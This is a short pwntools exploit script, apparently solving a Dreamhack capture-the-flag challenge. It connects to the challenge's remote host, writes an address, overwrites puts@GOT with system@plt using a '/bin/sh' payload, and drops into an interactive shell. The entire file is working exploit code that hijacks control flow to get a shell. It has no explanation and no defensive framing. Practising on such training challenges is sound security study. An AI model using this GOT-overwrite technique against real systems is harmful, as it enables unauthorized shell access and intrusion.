
from pwn import *

e = ELF('./prob')
#p = process('./prob')
p = remote('host3.dreamhack.games', 16226)
# 1. str = 0x404018
p.sendlineafter(b'pt: ', b'4210712')

# 2. /bin/sh + puts@got overwrite
payload = b'/bin/sh\x00'
payload += p64(e.plt['system'])

p.sendlineafter(b'input: ', payload)

# 3. 쉘 대화
p.interactive()
